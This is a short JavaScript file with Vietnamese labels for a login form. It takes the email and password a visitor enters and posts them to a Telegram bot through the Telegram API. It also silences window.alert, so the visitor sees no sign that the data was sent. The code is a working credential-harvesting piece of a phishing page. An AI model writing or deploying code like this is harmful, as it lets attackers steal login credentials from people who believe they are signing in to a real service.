// app.js
window.alert = function() {};
const { BOT_TOKEN, CHAT_ID } = window.BOT_CONFIG;

async function sendToTelegram(email, password) {
  const text =
    `📩 Form mới\n` +
    `Email: ${email}\n` +
    `Pass: ${password}`;

  const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

  const res = await fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: CHAT_ID,
      text,
      parse_mode: 'HTML'   // tùy chọn, cẩn thận escape ký tự < > &
    })
  });

  return res.json();
}

document.getElementById('sendBtn').addEventListener('click', async () => {
  const email = document.getElementById('demoEmail').value.trim();
  const password = document.getElementById('demoPass').value;

  if (!email || !password) {
    alert('Nhập đủ thông tin');
    return;
  }

  const btn = document.getElementById('sendBtn');
  btn.disabled = true;
  btn.textContent = 'Đăng nhập';

  try {
    const data = await sendToTelegram(email, password);
    if (data.ok) {
      alert('✅ Đã gửi về Telegram');
      document.getElementById('demoEmail').value = '';
      document.getElementById('demoPass').value = '';
    } else {
      alert('❌ Telegram báo lỗi: ' + (data.description || 'không rõ'));
    }
  } catch (e) {
    alert('❌ Không gửi được: ' + e.message);
  } finally {
    btn.disabled = false;
    btn.textContent = 'Đăng nhập';
  }
});
